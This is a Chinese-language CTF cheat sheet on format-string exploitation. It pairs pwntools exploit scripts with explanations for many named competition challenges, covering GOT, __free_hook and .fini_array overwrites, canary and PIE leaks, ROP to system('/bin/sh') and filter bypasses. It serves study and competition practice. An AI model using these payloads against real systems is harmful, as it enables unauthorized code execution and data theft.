# CTF Pwn - 格式化字符串利用

## 目录
- [格式化字符串基础](#format-string-basics)
- [参数重定向（非位置化 %n 技巧）](#argument-retargeting-non-positional-n-trick)
- [盲打 Pwn（未提供二进制）](#blind-pwn-no-binary-provided)
- [带过滤绕过的格式化字符串](#format-string-with-filter-bypass)
- [格式化字符串泄露 Canary + PIE](#format-string-canary--pie-leak)
- [通过格式化字符串覆盖 __free_hook（glibc < 2.34）](#__free_hook-overwrite-via-format-string-glibc--234)
- [.rela.plt / .dynsym 修补](#relaplt--dynsym-patching)
- [利用格式化字符串操纵游戏状态（UTCTF 2026）](#format-string-for-game-state-manipulation-utctf-2026)
- [格式化字符串覆盖保存的 EBP 实现 .bss 栈迁移（PlaidCTF 2015）](#format-string-saved-ebp-overwrite-for-bss-pivot-plaidctf-2015)
- [argv\[0\] 覆盖实现栈破坏信息泄露（HITCON CTF 2015）](#argv0-overwrite-for-stack-smash-info-leak-hitcon-ctf-2015)
- [格式化字符串 .fini_array 循环实现多阶段利用（Codegate 2016）](#format-string-fini_array-loop-for-multi-stage-exploitation-codegate-2016)
- [用连续 %p 绕过 __printf_chk（VolgaCTF 2017）](#__printf_chk-bypass-with-sequential-p-volgactf-2017)
- [单次 printf 调用中同时泄露 + 覆盖 GOT（picoCTF 2017）](#leak--got-overwrite-in-single-printf-call-picoctf-2017)
- [Objective-C %@ 格式说明符利用（SHA2017）](#objective-c--format-specifier-exploitation-sha2017)
- [strlen 整数截断绕过（ASIS CTF Finals 2017）](#strlen-integer-truncation-bypass-asis-ctf-finals-2017)
- [通过缓冲区溢出覆盖 printf_function_table（34C3 CTF 2017）](#printf_function_table-overwrite-via-buffer-overflow-34c3-ctf-2017)
- [栈上 scanf 格式化字符串覆盖（TUCTF 2017）](#scanf-format-string-on-stack-overwrite-tuctf-2017)
- [通过 ROT13 编码的格式化字符串利用（SunshineCTF 2018）](#format-string-exploit-through-rot13-encoding-sunshinectf-2018)
- [HTTP User-Agent 中的格式化字符串泄露 PIE（X-MAS CTF 2018）](#format-string-in-http-user-agent-for-pie-leak-x-mas-ctf-2018)
- [小缓冲区中的空字节地址碎片化（FireShell 2019）](#null-byte-address-fragmentation-in-small-buffers-fireshell-2019)

---

## 格式化字符串基础

- 泄露栈：`%p.%p.%p.%p.%p.%p`
- 泄露特定偏移：`%7$p`
- 写入值：`%n`（4 字节）、`%hn`（2 字节）、`%hhn`（1 字节）、`%lln`（8 字节）
- 通过 GOT 覆盖实现代码执行

**写入大小说明符（x86-64）：**
| 说明符 | 写入字节数 | 用途 |
|-----------|---------------|----------|
| `%n` | 4 | 32 位值 |
| `%hn` | 2 | 分段写入 |
| `%hhn` | 1 | 精确字节写入 |
| `%lln` | 8 | 完整 64 位地址（清除高字节） |

**重要：** 在 x86-64 上，GOT 项为 8 字节。使用 `%n`（4 字节）会留下旧 libc 地址的高字节垃圾数据。使用 `%lln` 写入完整 8 字节并将高位清零。

**任意读原语：**
```python
def arb_read(addr):
    # %7$s reads string at address placed at offset 7
    payload = flat({0: b'%7$s#', 8: addr})
    io.sendline(payload)
    return io.recvuntil(b'#')[:-1]
```

**任意写原语：**
```python
from pwn import fmtstr_payload
payload = fmtstr_payload(offset, {target_addr: value})
```

**手动 GOT 覆盖（x86-64）：**
```python
# Format: %<value>c%<offset>$lln + padding + address
# Address at offset 8 when format is 16 bytes

win = 0x4011f6
target_got = 0x404018  # e.g., printf@GOT

fmt = f'%{win}c%8$lln'.encode()  # Write 'win' chars then store to offset 8
fmt = fmt.ljust(16, b'X')        # Pad to 16 bytes (2 qwords)
payload = fmt + p64(target_got)  # Address lands at offset 6 + 16/8 = 8

# Note: This prints ~4MB of spaces - be patient waiting for output
```

**地址的偏移计算：**
- 缓冲区通常从偏移 6 开始（位于寄存器参数之后）
- 如果格式化字符串填充到 N 字节，地址的起始偏移为：`6 + N/8`
- 示例：16 字节格式 → 地址位于偏移 8
- 示例：32 字节格式 → 地址位于偏移 10
- 示例：64 字节格式 → 地址位于偏移 14

**用测试 payload 验证偏移：**
```python
# Put known address after N-byte format, check with %<calculated_offset>$p
test = b'%8$p___XXXXXXXXX'  # 16 bytes
payload = test + p64(0xDEADBEEF)
# Should print 0xdeadbeef if offset 8 is correct
```

**GOT 目标选择：**
- 如果 `exit@GOT` 不起作用，尝试其他 GOT 项
- `printf@GOT`、`puts@GOT`、`putchar@GOT` 是不错的替代目标
- 选择在格式化字符串漏洞之后才会被调用的函数作为目标
- 在反汇编中检查调用顺序以挑选最佳目标

**关键洞察：** 格式化字符串漏洞可通过发送 `%p.%p.%p` 作为输入来识别——如果输出中出现十六进制地址，说明程序把用户输入直接作为格式参数传给了 `printf`/`sprintf`。这同时提供任意读（配合目标地址使用 `%s`）和任意写（`%n` 家族）原语。

## 参数重定向（非位置化 %n 技巧）

当你无法嵌入地址（输入过滤、换行问题）但仍可使用 `%n`，且有一个栈指针可作为参数使用时，可采用此技巧。

**核心思路：** 非位置化说明符按顺序消耗参数。你可以在某个*未来的*参数（它本身是一个指针）被使用之前覆盖它，然后将其用作任意写目标。

**为什么用非位置化：** 位置化格式（`%22$hn`）会被 glibc 预先缓存，因此在解析之后修改底层栈槽不会改变指针。非位置化 `%n` 可避开这个缓存。

**工作流程（示例）：**
1. 泄露偏移：找到一个可覆盖的栈指针参数（例如栈上保存的 `rbp`）。
2. 用 `%c` 推进参数索引（每个 `%c` 消耗一个参数）。
3. 用 `%n` 将 4 字节值写入该指针槽（例如让 arg22 指向 `exit@GOT`）。
4. 输出额外字符并使用 `%hn` 将低 2 字节写入重定向后的指针。

**模式（概念示意）：**
```text
%c%c%c...%c      # consume args to reach pointer slot
%<big>c%n        # overwrite pointer slot to target_addr (e.g., exit@GOT)
%<delta>c%hn     # write low 2 bytes of win to that GOT entry
```

**计算宽度：**
- 写入 `target_addr`（使用 `%n`）后，已打印的计数为 `C`。
- 要用低 2 字节 `W` 写入（使用 `%hn`），需打印：
  - `delta = (W - (C % 65536)) mod 65536`

**适用场景：**
- 无 PIE / Partial RELRO（GOT 可写）
- 能够承受大量输出（数百万字符）

**栈布局探测（寻找输入偏移）：**
```text
%1$p %2$p %3$p ... %50$p
```
- 你的输入出现在某个偏移处（通常是 6-8）
- Canary：形如 `0x...00`（末尾为空字节）
- 保存的 RBP：栈地址模式
- 返回地址：代码地址（PIE 或 libc）

## 盲打 Pwn（未提供二进制）

当未提供二进制文件时，使用格式化字符串来探明一切：

**1. 确认漏洞：**
```text
> %p-%p-%p-%p
0x563b6749100b-0x71-0xffffffff-0x7ffff9c37b80
```

**2. 通过泄露栈来发现保护机制：**
- 找到 canary（偏移 ~39，模式 `0x...00`）
- 找到保存的 RBP（偏移 ~40，栈地址）
- 找到返回地址（偏移 ~41-43，代码指针）

**3. 确定 PIE 基址：**
- 泄露指向 main/二进制的返回地址
- 减去已知偏移得到基址（可能需要猜测）

**4. 转储 GOT 以识别 libc：**
```python
# Read GOT entries for known functions
puts_addr = arb_read(pie_base + got_puts_offset)
stack_chk_addr = arb_read(pie_base + got_stack_chk_offset)
```

**5. 交叉比对 libc 数据库：**
- https://libc.rip/
- 输入多个函数地址以确定确切的 libc 版本

**关键洞察：** 在没有二进制文件的情况下进行盲打需要系统化探测：泄露栈值以找到 canary/PIE/libc 指针，使用任意读转储 GOT 项，将泄露的地址与 libc 数据库交叉比对以识别确切的版本，然后计算 one_gadget 或 system() 的偏移。

**6. 计算 libc 基址：**
```python
# From leaked __libc_start_main return or similar
libc.address = leaked_ret_addr - known_offset
```

**常见栈偏移（x86_64）：**
| 偏移 | 典型内容 |
|--------|-----------------|
| 6-8 | 用户输入缓冲区 |
| ~39 | 栈 canary |
| ~40 | 保存的 RBP |
| ~41-43 | 返回地址 |

## 带过滤绕过的格式化字符串

**模式（Cvexec）：** `filter_string()` 会剥离 `%`，但可用 `%%%p` 绕过。

**过滤绕过：** 如果过滤器检查 `%` 后面的相邻字符：
- `%p` → 被过滤
- `%%p` → 被正确转义（打印字面量 `%p`）
- `%%%p` → 第三个 `%` 保留下来，打印栈值

**通过格式化字符串覆盖 GOT（使用 `%hhn` 逐字节写入）：**
```python
# Write last 3 bytes of debug() addr to strcmp@GOT across 3 payloads
# Pad address to consistent stack offset (e.g., 14th position)
for byte_offset in range(3):
    target = got_strcmp + byte_offset
    byte_val = (debug_addr >> (byte_offset * 8)) & 0xff
    # Calculate chars to print, accounting for previous output
    payload = f"%%%dc%%%d$hhn" % (byte_val - prev_written, 14)
    payload = payload.encode().ljust(48, b'X') + p64(target)
```

## 格式化字符串泄露 Canary + PIE

**模式（My Little Pwny）：** 利用格式化字符串漏洞泄露 canary 和 PIE 基址，然后进行缓冲区溢出。

**两阶段攻击：**
```python
# Stage 1: Leak via format string
io.sendline(b'%39$p.%41$p')  # Canary at offset 39, return addr at 41
leak = io.recvline()
canary = int(leak.split(b'.')[0], 16)
pie_base = int(leak.split(b'.')[1], 16) - known_offset

# Stage 2: Buffer overflow with known canary
win = pie_base + win_offset
payload = b'A' * buf_size + p64(canary) + p64(0) + p64(win)
io.sendline(payload)
```

## 通过格式化字符串覆盖 __free_hook（glibc < 2.34）

**模式（Notetaker, PascalCTF 2026）：** Full RELRO + No PIE + 格式化字符串漏洞。无法覆盖 GOT，但 `__free_hook` 可写。

**关键洞察：** `free(ptr)` 会将 `ptr` 作为第一个参数传入 `rdi`。如果 `__free_hook = system`，那么 `free("cat flag")` 就会执行 `system("cat flag")`。

```python
# 1. Leak libc via format string
p.sendline(b'%43$p')  # __libc_start_main return address
libc_base = int(leaked, 16) - LIBC_START_MAIN_RET_OFFSET

# 2. Write system() address to __free_hook
free_hook = libc_base + libc.symbols['__free_hook']
system_addr = libc_base + libc.symbols['system']
payload = fmtstr_payload(8, {free_hook: system_addr}, write_size='byte')

# 3. Trigger: send command as menu input, program calls free(input_buffer)
p.sendline(b'cat flag')  # free() → system("cat flag")
```

**适用时机：** Full RELRO（无法覆盖 GOT）+ glibc < 2.34（hook 仍然存在）。对于 glibc >= 2.34，hook 已被移除——改为以返回地址或 `_IO_FILE` 结构体为目标。

## .rela.plt / .dynsym 修补

**适用时机：** GOT 地址包含坏字节（例如 0x0a 配合 fgets 时），导致直接覆盖 GOT 不可行。要求 `.rela.plt` 和 `.dynsym` 位于可写内存中。

**技术：** 修改 `.rela.plt` 重定位条目的符号索引以指向不同的符号，然后修补 `.dynsym` 中该符号的 `st_value` 为 `win()` 的地址。当原函数被调用时，动态链接器读取被修补的重定位并跳转到 `win()`。

```python
# Key addresses (from readelf -S)
REL_SYM_BYTE = 0x4006ec   # .rela.plt[exit].r_info byte containing symbol index
STDOUT_STVAL_LO = 0x4004e8  # .dynsym[11].st_value low halfword
STDOUT_STVAL_HI = 0x4004ea  # .dynsym[11].st_value high halfword

# Format string writes via %hhn (8-bit) and %hn (16-bit)
# 1. Write symbol index 0x0b to r_info byte
# 2. Write win() address low halfword to st_value
# 3. Write win() address high halfword to st_value+2
```

**当 GOT 含有坏字节但 .rela.plt/.dynsym 没有时：** 该技术绕过了所有 GOT 字节限制，因为你从不直接写入 GOT。

**关键洞察：** 当 GOT 地址包含坏字节（例如 `0x0a` 配合 `fgets` 时）时，避免直接写入 GOT。改为修补 `.rela.plt` 将重定位重定向到不同的 `.dynsym` 条目，然后用目标地址覆盖该符号的 `st_value`。动态链接器会在下一次调用时沿被修补的链路执行。

---

## 利用格式化字符串操纵游戏状态（UTCTF 2026）

**模式（Small Blind）：** 扑克/卡牌游戏中玩家名存在格式化字符串漏洞。栈上包含指向游戏状态变量（玩家筹码、庄家筹码）的指针。写入任意值以满足获胜条件。

**关键洞察：** `%n` 写入到目前为止已打印的字符数。使用 `%Xc` 控制该计数，然后使用 `%N$n` 写入第 N 个栈参数（它指向某个游戏变量）。

**利用过程：**
```python
from pwn import *

p = remote('challenge.utctf.live', 7255)
p.recvuntil(b'Enter your name: ')

# %1000c prints 1000 chars (padding), then %7$n writes 1000 to stack pos 7
# Stack position 7 = pointer to player_chips variable
p.sendline(b'%1000c%7$n')

# Player now has 1000 chips → triggers win condition
# Collect flag from game output
```

**探测流程：**
1. **确认格式化字符串：** 将 `%p.%p.%p.%p` 作为名字发送，检查是否有十六进制泄露
2. **映射栈位置：** 尝试 `%6$n`、`%7$n`、`%8$n`，配合不同的 `%Xc` 值
3. **识别哪个变量发生变化：** 比较操作前后的游戏输出（筹码、分数、生命值）
4. **确定获胜条件：** 可能是 `player_chips >= threshold` 或 `player > dealer`
5. **构造制胜 payload：** 将玩家筹码设为高值（`%9999c%7$n`）或将庄家筹码设为 0（`%6$n`）

**栈上常见的游戏状态模式：**
| 位置 | 典型变量 |
|----------|-----------------|
| 6 | 指向庄家/对手状态的指针 |
| 7 | 指向玩家状态的指针 |
| 8-10 | 分数、生命值、物品栏 |

**当 `%n` 写入相邻变量时：** 如果玩家和庄家的筹码在内存中相邻（相距 4 字节），位置 N 和 N+1 分别指向它们。将 0 写入庄家（打印 0 个字符时使用 `%N$n`），将高值写入玩家（`%9999c%(N+1)$n`）。

**关键洞察：** 游戏二进制中的格式化字符串漏洞比典型的 pwn 更简单——你不需要 shell，只需操纵游戏状态以触发获胜条件。将栈位置映射到游戏变量，然后写入获胜所需的值。

---

## 格式化字符串覆盖保存的 EBP 实现 .bss 栈迁移（PlaidCTF 2015）

**模式（EBP）：** 格式化字符串缓冲区位于 `.bss`（固定地址）而不是栈上。经典的 `%n` 任意写需要栈上存在攻击者地址，这在 `.bss` 缓冲区的情况下是不可能的。改为覆盖保存的 EBP，将函数尾声（`leave; ret`）重定向到 `.bss` 缓冲区。

**`leave; ret` 的工作原理：**
```asm
leave:  mov esp, ebp    ; esp = saved_ebp
        pop ebp         ; ebp = [saved_ebp]
ret:    pop eip         ; eip = [saved_ebp + 4]
```

**`.bss` 缓冲区（地址 `0x0804A080`）中的利用布局：**
```text
[addr_of_buf-4][padding_to_write_value][%n][shellcode...]
```
将 `buf_addr - 4`（例如 `0x0804A07C`）通过 `%n` 写入保存的 EBP。函数返回时，`leave` 将 `esp = 0x0804A07C`，随后 `ret` 跳转到 `0x0804A080` 处的值——即 shellcode 的起始位置。

**关键洞察：** 当格式化字符串缓冲区位于固定的 `.bss` 地址（而非栈上）时，覆盖保存的 EBP 可将栈迁移到 `.bss`。`leave; ret` 尾声使用 EBP 设置 ESP，因此控制 EBP 就控制了 `ret` 从哪里读取 EIP。将 shellcode 地址（或 ROP 链）放在 `buf_addr`，将 shellcode 放在 `buf_addr + offset`。

---

## argv[0] 覆盖实现栈破坏信息泄露（HITCON CTF 2015）

**模式（nanana）：** 当栈 canary 被破坏时，glibc 的 `__stack_chk_fail` 会打印：`*** stack smashing detected ***: <argv[0]> terminated`。由于 `argv[0]` 是存储在栈上的指针，将其覆盖为某个 secret（例如全局密码缓冲区）的地址，就能通过崩溃消息泄露该 secret。

**攻击步骤：**
1. 溢出越过 canary（故意破坏它）
2. 继续覆盖栈以到达 `argv[0]`（指向程序名的指针）
3. 将 `argv[0]` 替换为目标数据的地址（例如 `0x601090` = `g_password`）
4. 栈破坏处理程序会打印：`*** stack smashing detected ***: <password_contents>`

```python
# Overflow to overwrite argv[0] with address of global password
payload = b"A" * canary_offset     # reach canary (deliberately corrupt it)
payload += b"B" * (argv0_offset - canary_offset)  # padding to argv[0]
payload += p64(password_addr)      # overwrite argv[0] -> password string
```

**关键洞察：** 触发 `__stack_chk_fail` 的“失败”利用在 `argv[0]` 被覆盖后会变成信息泄露。这可作为第一阶段使用：泄露 secret（密码、canary、地址），然后在第二个连接中用于真正的利用。其可行是因为 `argv` 存储在栈上、位于局部变量之上。

---

## 格式化字符串 .fini_array 循环实现多阶段利用（Codegate 2016）

**模式：** 当 `printf()` 之后没有 GOT 函数被调用时，通过将 `.fini_array` 覆盖为 `main()`，在多次重执行之间串联多次格式化字符串写入：

1. **阶段 1：** 覆盖 `.fini_array[0]` 为 `main()`，泄露 libc + 栈指针
2. **阶段 2：** 覆盖 `printf@GOT` 为 `system()`，覆盖 `__stack_chk_fail@GOT` 为 `main()`
3. **阶段 3：** 故意破坏栈 canary，使 `__stack_chk_fail` 重入 `main()`。此时 `printf(input)` 已变为 `system(input)` —— 发送 `/bin/sh`

```python
# Stage 1: loop back via .fini_array, leak addresses
payload = fmtstr_payload(offset, {fini_array: main_addr})
# Stage 2: redirect printf to system, set up canary fail re-entry
payload = fmtstr_payload(offset, {printf_got: system, stack_chk_got: main_addr})
# Stage 3: corrupt canary -> __stack_chk_fail -> main -> system(input)
```

**关键洞察：** `.fini_array` 条目会在 `main()` 返回时被调用。将其覆盖为 `main()` 可形成执行循环，用于多阶段格式化字符串攻击。当该 GOT 项被重定向后，故意破坏 canary 会触发 `__stack_chk_fail` 作为受控的重入向量。

**参考：** Codegate 2016

---

## 用连续 %p 绕过 __printf_chk（VolgaCTF 2017）

**模式：** `__printf_chk()` 阻止 `%n` 写入和直接参数访问（`%123$p`）。通过串联连续的 `%p` 说明符到达所需的栈偏移来绕过。

```python
from pwn import *

# __printf_chk restrictions:
# - No %n/%hn/%hhn writes
# - No direct access: %123$p fails
# - Sequential access still works: %p%p%p...

# Leak canary at stack offset 267:
payload = "%p." * 267 + "%p"  # sequential %p to offset 267
io.sendline(payload.encode())
response = io.recvline().decode()
leaks = response.split(".")
canary = int(leaks[266], 16)  # 267th value (0-indexed)

# Leak libc return address at offset 269:
payload = "%p." * 269 + "%p"
io.sendline(payload.encode())
response = io.recvline().decode()
leaks = response.split(".")
libc_ret = int(leaks[268], 16)
libc_base = libc_ret - known_offset

# Then use stack overflow for ROP since format string write is blocked
payload = b"A" * buf_size
payload += p64(canary)
payload += p64(0)           # saved rbp
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(system_addr)
io.sendline(payload)
```

**关键洞察：** 虽然 `__printf_chk` 阻止了 `%n` 和直接参数访问（`%N$`），但它仍允许连续格式说明符。串联数百个 `%p` 即可到达任意栈偏移，即使在无写能力的情况下也能实现泄露（canary、libc、PIE）。随后再结合另一个单独的溢出漏洞完成写入阶段。

**识别时机：** 二进制使用了 `__printf_chk` 或 `__fprintf_chk`（在反汇编中或在 `__fortify_source` 可见）。直接的 `%N$p` 失败，但连续的 `%p%p%p...` 仍然有效。输出可能非常大——需使用分隔符小心解析。

**参考：** VolgaCTF 2017

---

## 单次 printf 调用中同时泄露 + 覆盖 GOT（picoCTF 2017）

**模式：** 当格式化字符串漏洞之后紧跟着 `exit(0)` 时，可在单次 printf 调用中同时完成地址泄露和 GOT 覆盖。

```python
from pwn import *

# Must leak libc AND redirect exit() in one printf call
# Layout: padding + dummy_addr + %leak$p + %Nc + %write$hn + padding + got_addr

exit_got = elf.got['exit']
main_addr = elf.sym['main']
target_low16 = main_addr & 0xFFFF

payload = b'e_______'                     # 8 bytes padding
payload += p64(0x4141414141)              # dummy (consumed by leak specifier)
payload += b' %25$p'                      # leak libc address at offset 25
# Calculate bytes needed: target_low16 - bytes_written_so_far
bytes_written = len(payload)
padding_needed = (target_low16 - bytes_written) % 0x10000
payload += f'%{padding_needed}c%19$hn'.encode()  # write low 2 bytes to offset 19
payload += b'A' * ((8 - (len(payload) % 8)) % 8) # alignment to 8 bytes
payload += p64(exit_got)                  # address for %19$hn write

# Result: leaks libc via %25$p AND overwrites exit@GOT via %19$hn
# exit() jumps back to main for second-stage exploitation
io.sendline(payload)

# Parse leaked libc address from output
io.recvuntil(b' 0x')
libc_leak = int(io.recv(12), 16)
libc_base = libc_leak - known_offset

# Second pass: now with libc known, overwrite for shell
# ...
```

**关键洞察：** 单次 `printf` 可以同时执行读（`%p`）和写（`%hn`）。当 `exit()` 紧跟在漏洞之后时，可在泄露 libc 的同一次调用中将 `exit@GOT` 覆盖为 `main` 的地址，为完整利用创建重入点。关键在于仔细计算偏移，使泄露说明符和写说明符引用正确的栈位置。

**识别时机：** 格式化字符串漏洞在 `exit()` 或其他终止函数之前只有一次机会。单次调用技术避免了在建立循环或重入机制之前对它提出需求。

**参考：** picoCTF 2017

---

## Objective-C %@ 格式说明符利用（SHA2017）

**模式：** Objective-C 的 `NSLog` 及相关函数支持 `%@` 格式说明符，它会调用 `objc_msg_lookup(rdi, ...)`，将对应的栈值视为 Objective-C 对象指针。控制 `%N$@` 所指向的栈值即可控制 `rdi`。对 `objc_msg_lookup` 的分析揭示了在特定构造条件下可到达的 `call rax` gadget，从而能够一击完成执行。

**机制：**
```text
NSLog(@"Hello %@", user_input)
    → %@ consumes next argument from stack
    → argument is treated as Objective-C object pointer (rdi)
    → objc_msg_lookup(rdi, "description") is called
    → if [rdi+8] == 0 (ISA check fails), execution reaches: call rax
    → rax is under attacker control via the crafted "object"
```

**利用：**
```python
# Craft a fake Objective-C object on the stack via format string write
# Object layout: [isa_ptr][method_list_ptr][...]
# Set isa_ptr = 0 to reach the call rax path in objc_msg_lookup
# Set rax = one_gadget or system() via prior %n writes

# Locate %N$@ position: stack offset where fake object pointer lands
# Use %n to write fake object address at the right stack slot
# Then trigger %@ to call objc_msg_lookup → call rax → shell
payload = b'%<distance>c%<write_offset>$lln'  # write fake obj addr
payload += b'%<obj_offset>$@'                  # trigger call rax
```

**关键洞察：** Objective-C 格式化字符串包含 `%@`，它会通过 objc 运行时对一个栈指针调用 `objc_msg_lookup`——从而将只读的 FSB 转变为受控调用原语。当 ISA 指针检查失败时即可到达 `call rax` gadget，它位于 `objc_msg_lookup` 内部，因此构造一个“空 ISA”对象就足以重定向执行流。

**参考：** SHA2017

---

## strlen 整数截断绕过（ASIS CTF Finals 2017）

**模式：** 二进制通过检查 `strlen(input)+1` 以内的每个字符是否为小写来过滤格式化字符串输入。然而 `strlen()` 的结果被转换为 `int8_t`：当输入长度为 255 时，`(int8_t)(255 + 1)` 溢出为 0，使清洁检查窗口坍缩为空范围。放在第 255 字节之后的 `%n` 等格式说明符完全绕过了过滤。

**漏洞代码模式：**
```c
void filter(char *input) {
    int8_t len = (int8_t)strlen(input);  // truncates at 255 → wraps to -1 or 0
    for (int8_t i = 0; i <= len; i++) {  // at len==-1 (255 cast): 0 <= -1 is false
        if (!islower(input[i]))
            reject();
    }
}
```

**利用：**
```python
# Pad with 255 lowercase bytes, then place %n-based payload starting at byte 255
# The filter checks bytes 0..len, but len wraps to -1 (or 0+1=0), so no bytes checked
filler = b'a' * 255
exploit_suffix = b'%7$n' + p64(target_addr)  # unchecked bytes
payload = filler + exploit_suffix
```

**关键洞察：** 将 `strlen()` 转换为 `int8_t` 会在长度 255 处产生有符号溢出，使清洁检查窗口归零。放置在第 255 字节及之后的任何 payload 内容都会逃过过滤。当长度字段存储在带符号类型或短类型中时，要始终检查是否存在整数截断。

**参考：** ASIS CTF Finals 2017

---

## 通过缓冲区溢出覆盖 printf_function_table（34C3 CTF 2017）

**模式：** 利用 glibc 内部的 printf 分发表，将缓冲区溢出转变为信息泄露，无需格式化字符串漏洞。当 `printf_function_table` 非 NULL 时，glibc 会通过 `printf_arginfo_table` 而不是默认处理程序来分发格式说明符。

**机制：**
1. 通过缓冲区溢出创建伪造的 `printf_arginfo_size_function` 结构，指向 `_fortify_fail`
2. 覆盖 `__libc_argv`，使 `_fortify_fail` 打印 flag 而不是真实的 `argv[0]`
3. 将 `printf_function_table` 设为非 NULL 值（触发替代分发路径）
4. 将 `printf_arginfo_table` 指向伪造结构

**分发的工作方式：**
```c
// Inside glibc's printf implementation:
if (__printf_function_table != NULL) {
    // Alternate path: look up handler via printf_arginfo_table
    int spec_index = format_char;  // e.g., 'd' = 100
    // Calls printf_arginfo_table[spec_index](...)
    // → redirected to _fortify_fail
}

// _fortify_fail prints:
//   "*** buffer overflow detected ***: %s terminated\n", __libc_argv[0]
// If __libc_argv[0] points to the flag → flag is leaked
```

**利用：**
```python
from pwn import *

# Addresses determined from libc
printf_function_table = libc_base + PRINTF_FUNCTION_TABLE_OFF
printf_arginfo_table = libc_base + PRINTF_ARGINFO_TABLE_OFF
libc_argv = libc_base + LIBC_ARGV_OFF
fortify_fail = libc_base + FORTIFY_FAIL_OFF

# Step 1: Overflow to overwrite __libc_argv to point to flag location
# Step 2: Create fake arginfo table entry pointing to _fortify_fail
# Step 3: Set printf_function_table to non-NULL
# Step 4: Set printf_arginfo_table to fake table

# Any subsequent printf with a format specifier (e.g., %d, %s)
# triggers: printf_arginfo_table['d'] → _fortify_fail
# _fortify_fail reads __libc_argv[0] → prints flag contents
```

**关键洞察：** 当 `printf_function_table` 非 NULL 时，glibc 会通过 `printf_arginfo_table` 分发格式说明符。同时覆盖二者即可将任意 printf 格式说明符重定向到任意函数。结合 `_fortify_fail`（它会打印 `__libc_argv[0]`），即可把缓冲区溢出变成信息泄露，而无需格式化字符串漏洞。

**识别时机：** 缓冲区溢出能够触及 glibc 全局变量，但没有直接的格式化字符串漏洞。目标二进制在溢出之后调用带格式说明符的 `printf`。当目标是信息外泄（泄露 flag）而非代码执行时很有用。

**参考：** 34C3 CTF 2017

---

## 栈上 scanf 格式化字符串覆盖（TUCTF 2017）

**模式：** 当 `scanf` 的格式化字符串（例如 `"%30s"`）存储在栈上而非 `.rodata` 中、且紧邻用户输入缓冲区时，第一次输入可以溢出到格式说明符本身，从而扩大下一次调用允许的读取大小。

**两阶段溢出：**
```python
from pwn import *

# Stage 1: Overflow the scanf format string on the stack
# Format "%30s" is stored 0x14 bytes after the input buffer
# Overwrite it to become "%99s"
payload0 = b"0" * 0x14 + p32(0x73393925)  # 0x73393925 = "%99s" in little-endian
io.sendline(payload0)

# Stage 2: scanf now reads up to 99 bytes instead of 30
# Use the expanded buffer to reach and overwrite the return address
payload1 = b"0" * 0x31 + p32(win_addr)     # 0x31 bytes padding + return address
io.sendline(payload1)
```

**栈布局：**
```text
+0x00: input_buffer[30]    ← scanf reads here
+0x14: format_string[4]    ← "%30s" (overwritten to "%99s")
  ...
+0x31: saved_ebp
+0x35: return_address       ← target for stage 2
```

**关键洞察：** 如果 `scanf` 的格式说明符位于栈上（不在 `.rodata` 中），第一次输入可以覆盖它以扩大读取大小，然后第二次输入使用扩大后的格式到达返回地址。两阶段溢出：先扩大格式字符串，再利用扩大后的缓冲区。检查反汇编以判断格式字符串是否栈分配——看 `lea` 是来自 `rbp`/`rsp` 偏移（栈上），还是 `lea` 来自 `rip` 相对地址（`.rodata`）。

**识别时机：** 二进制使用 `scanf`，其格式字符串限制输入长度（例如 `%30s`），但溢出距离返回地址还差一点。如果格式字符串是栈上的局部变量而非字符串字面量，这种两阶段技术即可补足差距。

**参考：** TUCTF 2017

---

## 通过 ROT13 编码的格式化字符串利用（SunshineCTF 2018）

**模式：** 一个“ROT13 加密服务”在将用户输入传给 `printf` 之前先对其应用 ROT13。泄露地址并构造格式化字符串 payload，但要先对其进行 ROT13 编码，使其经受转换后仍完整地到达 `printf`。

**攻击链：**
1. 输入在到达 `printf` 之前被二进制进行 ROT13 编码
2. ROT13 是自逆的：`rot13(rot13(x)) = x`
3. 预先用 ROT13 编码格式化字符串 payload，使转换后产生预期的格式说明符
4. 通过 ROT13 编码的 `%p` 说明符泄露 libc 和程序地址
5. 构造 `fmtstr_payload` 将 `strlen@GOT` 覆盖为 `system`，然后发送 `/bin/sh`

```python
import codecs
from pwn import *

def rot13(s):
    return codecs.encode(s, 'rot_13')

io = remote('target', 1337)

# Stage 1: Leak addresses through ROT13 transform
# rot13('%2$x|%3$x') produces encoded string; after binary's rot13, printf sees '%2$x|%3$x'
io.sendline(rot13('%2$x|%3$x').encode())
leak = io.recvline().decode()
libc_leak, prog_leak = leak.split('|')
libc_base = int(libc_leak, 16) - known_offset
prog_base = int(prog_leak, 16) - known_offset

# Stage 2: Overwrite strlen@GOT with system via format string
strlen_got = prog_base + elf.got['strlen']
system_addr = libc_base + libc.symbols['system']
writes = {strlen_got: system_addr}
payload = fmtstr_payload(7, writes)

# ROT13-encode the entire payload so binary's rot13 produces the real fmt string
encoded_payload = rot13(payload.decode('latin-1')).encode('latin-1')
io.sendline(encoded_payload)

# Stage 3: Send /bin/sh -- strlen("/bin/sh") now calls system("/bin/sh")
io.sendline(b'/bin/sh')
io.interactive()
```

**关键洞察：** 当输入在到达 printf 之前被转换（ROT13、Caesar 等）时，用逆变换预先编码格式化字符串 payload。ROT13 是自逆的，因此 `rot13(rot13(payload)) = payload` 可完整到达 printf。这适用于格式化字符串 sink 之前应用的任何可逆变换——XOR、base64、替换密码等。

**参考：** SunshineCTF 2018

---

## HTTP User-Agent 中的格式化字符串泄露 PIE（X-MAS CTF 2018）

**模式：** 一个以 PIE 编译的 HTTP 服务器会将 `User-Agent` 请求头通过 `printf(ua)` 记入日志。不存在其他信息泄露原语，但栈 canary 和 PIE 基址都位于日志记录的栈帧附近。一次请求即可在单个响应中同时泄露两者。

```python
# Leak canary at offset 6, PIE base at offset 7
r = requests.get('http://target/', headers={'User-Agent': '%6$p.%7$p'})
canary, pie = [int(x, 16) for x in r.text.strip().split('.')]
pie_base = pie - elf.sym['main']
```

**关键洞察：** 任何被解析进格式化字符串 sink 的请求头，都会把远程 HTTP 服务器变成泄露 oracle。在假设需要本地二进制原语之前，先检查日志、错误消息和被反射的请求头。

**参考：** X-MAS CTF 2018 — I want that toy，writeup 12672

---

## 小缓冲区中的空字节地址碎片化（FireShell 2019）

**模式：** 漏洞缓冲区只有 16 字节，因此典型的 `fmtstr_payload(offset=..., writes={addr: val})` 会失败，因为 `printf` 会在 `addr` 中的第一个空字节处停止。解决办法是把格式说明符放在缓冲区的*最前面*，把目标地址放在*最后面*——printf 会在遇到空字节之前先消耗格式字节。

```python
fmtstr = b"%9x%11$n" + b"\x20\x20\x60\x00\x00\x00\x00\x00"
# printf processes %9x%11$n using the address at offset 11 (the trailing 8 bytes)
# Writes 0x9 (from %9x count) to *0x602020
```

